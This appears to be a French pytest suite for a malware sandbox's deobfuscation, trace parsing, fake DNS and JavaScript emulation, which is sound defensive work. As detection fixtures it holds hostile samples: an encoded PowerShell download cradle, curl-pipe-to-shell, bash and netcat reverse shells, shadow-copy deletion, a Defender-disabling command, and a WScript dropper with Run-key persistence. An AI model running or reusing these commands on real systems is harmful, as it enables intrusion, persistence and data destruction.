"""Agent invité : désobfuscation, lecture des formats, traces, faux réseau, émulation JavaScript. Sans microVM."""
import base64
import json
import shutil
import struct
import subprocess
import sys

import pytest

from conftest import ROOT

GUEST = ROOT / "appliance" / "sandbox" / "guest"
sys.path.insert(0, str(GUEST))
import agent  # noqa: E402
import deob  # noqa: E402
import observe  # noqa: E402
import spambuntu_sandbox_report as rep  # noqa: E402


def ids(text):
    return {i for i, _ in deob.classify(text)}


# --------------------------------------------------------------------------- lecture statique

def test_powershell_layers_are_decoded():
    inner = "IEX (New-Object Net.WebClient).DownloadString('http://c2.test/a.ps1')"
    layers = deob.powershell("powershell -nop -w hidden -enc " + base64.b64encode(inner.encode("utf-16-le")).decode())
    assert "powershell_hidden" in ids(layers[0]) and "DownloadString" in layers[1] and "download_exec" in ids(layers[1]) and deob.urls_of(layers[1]) == ["http://c2.test/a.ps1"]
    assert "'Invoke-Expression'" in deob.powershell("""& ("{1}{0}{2}" -f 'nvoke-Expr','I','ession') $x""")[0]
    assert "'http://evil.test/y.ps1'" in deob.powershell("('ht'+'tp://ev'+'il.test/x').Replace('x','y.ps1')")[0]
    assert "'AB'" in deob.powershell("[char]65+[char]66")[0] and "calc" in "".join(deob.powershell("'c`al' ; \"cl`ac\"[-1..-4]; ('99','97','108','99') ; '99 97 108 99 46 101 120 101 32'"))


def test_batch_variables_and_carets():
    assert deob.batch("set a=power\nset b=shell\n%a%%b% -enc x\np^o^wershell\n%comspec:~-7%").splitlines()[2:] == ["powershell -enc x", "powershell", "cmd.exe"]


def test_visual_basic_strings_are_rebuilt():
    out = deob.visual_basic('Dim u\nu = "ht" & "tp://" & Chr(97) & StrReverse("tset.")\nShell "cmd /c start " & u\nShell u')
    assert "http://a.test" in out.splitlines()[2] and out.splitlines()[0] == "Dim u" and out.splitlines()[3] == 'Shell "http://a.test"'


def test_vba_decompression():
    body = b"\x00Attribut" + b"\x00e VB_Nam" + b"\x00e = \"M1\"" + b"\x00\r\nSub A("            # groupes de huit littéraux
    raw = b"\x01" + struct.pack("<H", 0xB000 | (len(body) + 2 - 3)) + body
    assert deob.vba_decompress(raw) == b'Attribute VB_Name = "M1"\r\nSub A(' and deob.vba_modules(b"xx" + raw) == ["Sub A("]
    assert deob.vba_modules(b"\xff" * 50) == [] and deob.vba_decompress(b"") == b"" and deob.vba_decompress(b"\x01\xff\xff\xff\xff") is not None


@pytest.mark.parametrize("text,expected", [
    ("curl http://x.test/a | sh", "download_exec"), ("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "reverse_shell"), ("nc 1.2.3.4 9 -e /bin/sh", "reverse_shell"), ("crontab -", "persistence_cron"),
    ("schtasks /create /tn x /tr y", "persistence_task"), ("vssadmin delete shadows /all", "deletes_backups"), ("Set-MpPreference -DisableRealtimeMonitoring $true", "disables_security"),
    ("mshta http://x.test/a.hta", "lolbin"), ("echo x >> ~/.bashrc", "persistence_shell"), ("Vos fichiers ont été chiffrés, payez en bitcoin", "ransom_note")])
def test_dangerous_commands_are_recognized(text, expected):
    assert expected in ids(text)


def test_ordinary_text_raises_nothing():
    assert ids("Bonjour,\nVeuillez trouver le compte rendu. Notre service reste ouvert. ls -la; echo bonjour; crontab -l") == set()


def test_shortcut_pdf_strings_and_page():
    d = b"L\0\0\0" + bytes.fromhex("0114020000000000c000000000000046") + struct.pack("<I", 0x20 | 0x80 | 0x8) + b"\0" * 52
    for s in ("..\\cmd.exe", "/c calc"):
        d += struct.pack("<H", len(s)) + s.encode("utf-16-le")
    assert agent.parse_lnk(d) == {"relative": "..\\cmd.exe", "arguments": "/c calc"}
    assert agent.pdf_string(b"(a\\(b\\)\\101\\n)") == "a(b)A\n" and agent.pdf_string(b"<414>") == "A@" and agent.pdf_string(b"<FEFF0041>") == "A"
    page = agent.Page()
    page.feed("<meta http-equiv=refresh content='0; url=https://a.test/'><form action='https://b.test/p'><input type=password></form><body onload='x()'><script>var a = 1 < 2;</script>"
              "<script language=vbscript>MsgBox 1</script><a href='javascript:go()'>x</a><img src=//c.test/p.png>")
    assert page.refresh == ["https://a.test/"] and page.actions == ["https://b.test/p"] and page.password and page.scripts == ["var a = 1 < 2;"] and page.basic == ["MsgBox 1"]
    assert page.handlers == ["x()", "go()"] and page.remote == ["//c.test/p.png"]


# --------------------------------------------------------------------------- traces

def test_strace_files_give_processes_files_and_connections(tmp_path):
    (tmp_path / "t.100").write_text(
        '1000.000 execve("/usr/bin/bash", ["bash", "/home/victime/a b.sh"], 0x7f /* 10 vars */) = 0\n'
        '1000.100 clone(child_stack=NULL, flags=CLONE_CHILD_CLEARTID|SIGCHLD, child_tidptr=0x7f) = 101\n'
        '1000.200 clone3({flags=CLONE_VM|CLONE_THREAD, child_tid=0x1}, 88) = 102\n'
        '1000.300 openat(AT_FDCWD</home/victime>, ".bashrc", O_WRONLY|O_CREAT|O_APPEND, 0666) = 3</home/victime/.bashrc>\n'
        '1000.400 connect(3<TCP:[1]>, {sa_family=AF_INET, sin_port=htons(4444), sin_addr=inet_addr("185.220.101.1")}, 16) = -1 EINPROGRESS (Operation now in progress)\n'
        '1000.500 openat(AT_FDCWD</home/victime>, "/home/victime/.ssh/id_rsa", O_RDONLY) = 4</home/victime/.ssh/id_rsa>\n'
        '1000.550 clock_nanosleep(CLOCK_REALTIME, 0, {tv_sec=300, tv_nsec=0}, 0x7f) = 0\n'
        'ligne abîmée\n1000.600 execve("/home/victime/caf\\303\\251", ["caf\\303\\251"], 0x7f) = -1 ENOENT (No such file or directory)\n')
    (tmp_path / "t.101").write_text('1000.150 execve("/usr/bin/curl", ["curl", "http://x.test/\\"a"], 0x7f) = 0\n')
    (tmp_path / "t.102").write_text('1000.250 unlink("/tmp/z") = 0\n')
    t = observe.Trace(str(tmp_path), 1000.0).load()
    assert [(p["pid"], p["ppid"], p["argv"]) for p in t.processes] == [(100, 0, ["bash", "/home/victime/a b.sh"]), (101, 100, ["curl", 'http://x.test/"a']), (100, 0, ["café"])]
    assert [(o["path"], o["write"]) for o in t.opens] == [("/home/victime/.bashrc", True), ("/home/victime/.ssh/id_rsa", False)]
    assert t.connects[0]["port"] == 4444 and t.connects[0]["udp"] is False and t.sleep_ms == 300000 and t.owner(102) == 100 and t.unlinks[0]["path"] == "/tmp/z"


def test_trace_directory_absent_is_harmless(tmp_path):
    assert observe.Trace(str(tmp_path / "rien"), 0).load().processes == []


def test_fake_dns_answers_every_name(tmp_path):
    seen = []
    net = observe.FakeNet(seen.append, str(tmp_path))
    question = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x02c2\x04test\x00\x00\x01\x00\x01"
    reply = net.answer(question)
    assert reply[:2] == b"\x12\x34" and reply[-4:] == bytes([198, 18, 0, 2]) and net.ips["198.18.0.2"] == "c2.test" and seen[0]["host"] == "c2.test"
    net.answer(question)
    assert len(seen) == 1                                                   # une seule entrée par nom
    with pytest.raises(IndexError):
        net.answer(b"\x00" * 12)                                             # ignoré par la boucle du serveur


def test_decoys_reveal_encryption_and_deletion(tmp_path, monkeypatch):
    docs = [tmp_path / n for n in ("a.txt", "b.txt", "c.txt")]
    for d in docs:
        d.write_text("texte ordinaire " * 50)
    base = {str(d): observe.digest_file(str(d))[0] for d in docs}
    import os
    locked = tmp_path / "a.txt.verrou"
    locked.write_bytes(os.urandom(4096))
    docs[0].unlink()
    docs[1].write_bytes(os.urandom(4096))
    fate = observe.check_decoys(base, [str(locked)])
    assert fate["encrypted"] == [str(docs[0]), str(docs[1])] and fate["deleted"] == [] and fate["modified"] == []


# --------------------------------------------------------------------------- rapport de l'agent

def _agent(tmp_path, **job):
    disk = tmp_path / "vdc"
    disk.write_bytes(b"\0" * rep.REPORT_DISK)
    return agent.Agent({"sha256": "a" * 64, "size": 1, "kind": "script", "name": "x", "timeout": 60, **job}, str(disk)), disk


def test_whatever_the_agent_records_passes_the_strict_check(tmp_path):
    a, disk = _agent(tmp_path)
    r = a.report
    for i in range(500):
        r.process(i, 0, "x" * 5000 + "\ud800", i)
        r.file("/tmp/" + "é" * 900 + str(i), "created", i, "b" * 64)
        r.network("tcp", "h" * 400, "", 80, "d" * 900 + str(i))
        r.behavior("download", f"preuve {i} " + "z" * 900, f"membre {i}")
        r.note("n" * 900 + str(i))
        r.code("t" * 500 + str(i), "shell", "c" * 9000)
        r.scenario("s" * 300 + str(i))
    r.urls("http://x.test/" + "u" * 900 + str(i) for i in range(500))
    r.flush()
    r.flush(final=True)
    raw, _, final = rep.unpack_disk(disk.read_bytes())
    clean = rep.clean(raw)
    assert final and len(clean["behaviors"]) == 80 and len(clean["processes"]) == 300


def test_agent_and_host_share_the_disk_format():
    assert agent.HEADER.format == rep.HEADER.format and agent.MAGIC == rep.MAGIC and agent.SLOT == rep.SLOT


def test_every_behavior_named_by_the_agent_is_in_the_catalog():
    import re
    text = (GUEST / "agent.py").read_text() + (GUEST / "deob.py").read_text()
    named = set(re.findall(r'\.behavior\("([a-z_]+)"', text)) | {n for n, _ in deob.PATTERNS} | {i for _, i in agent.PERSISTENCE} | {k for k, v in agent.Agent.IMPORTS.items() if v}
    assert named <= set(rep.CATALOG), named - set(rep.CATALOG)


# --------------------------------------------------------------------------- JavaScript

needs_qjs = pytest.mark.skipif(shutil.which("qjs") is None, reason="quickjs absent")


def emulate(tmp_path, mode, source, timeout=20):
    (tmp_path / "s.js").write_text(source)
    (tmp_path / "d").mkdir(exist_ok=True)
    subprocess.run(["qjs", "--std", str(GUEST / "jsemu.js"), mode, str(tmp_path / "e"), str(tmp_path / "d"), str(tmp_path / "s.js")], timeout=timeout, capture_output=True, check=False)
    return [json.loads(line) for line in (tmp_path / "e").read_text().splitlines()]


@needs_qjs
def test_wscript_dropper_is_seen_without_running_anything(tmp_path):
    ev = emulate(tmp_path, "wscript", """
        var s = new ActiveXObject("WScript.Shell"), x = new ActiveXObject("MSXML2.XMLHTTP"); x.OPEN("GET", "http://c2.test/a.exe", false); x.send();
        var p = s.ExpandEnvironmentStrings("%TEMP%") + "\\\\a.exe", a = new ActiveXObject("ADODB.Stream"); a.open(); a.type = 1; a.write(x.ResponseBody); a.savetofile(p, 2);
        WScript.Sleep(600000); eval("s.Ru" + "n(p, 0, false)"); s.RegWrite("HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\x", p); WScript.Quit(); s.Run("jamais");""")
    kinds = [e["kind"] for e in ev]
    run = next(e for e in ev if e["kind"] == "exec")
    assert run["downloaded"] and run["cmd"].endswith("a.exe") and {"net", "drop", "code", "sleep", "registry", "end"} <= set(kinds) and kinds.count("exec") == 1


@needs_qjs
def test_page_smuggling_a_file_is_seen(tmp_path):
    ev = emulate(tmp_path, "dom", "var b = new Blob([Uint8Array.from(atob('TVqQ'), c => c.charCodeAt(0))]); var a = document.createElement('a'); a.href = URL.createObjectURL(b); a.download = 'x.exe'; a.click();"
                                  "fetch('https://a.test/').then(r => r.text()).then(t => { location.href = 'https://b.test/' + t.length; });")
    drop = next(e for e in ev if e["kind"] == "drop")
    assert drop["path"].endswith("x.exe") and (tmp_path / "d" / "0").read_bytes() == b"MZ\x90" and any(e["kind"] == "smuggling" for e in ev)
    assert any(e["kind"] == "navigate" and e["url"].startswith("https://b.test/") for e in ev)


@needs_qjs
def test_acrobat_script_and_broken_script(tmp_path):
    ev = emulate(tmp_path, "pdf", "app.setTimeOut('app.launchURL(\"https://x.test/\")', 5); this.exportDataObject({cName: 'a.js', nLaunch: 2}); util.printf('%45000f', 1);")
    assert {"navigate", "pdf_export", "exploit"} <= {e["kind"] for e in ev}
    assert [e["kind"] for e in emulate(tmp_path, "wscript", "var = ;")] == ["error", "end"]
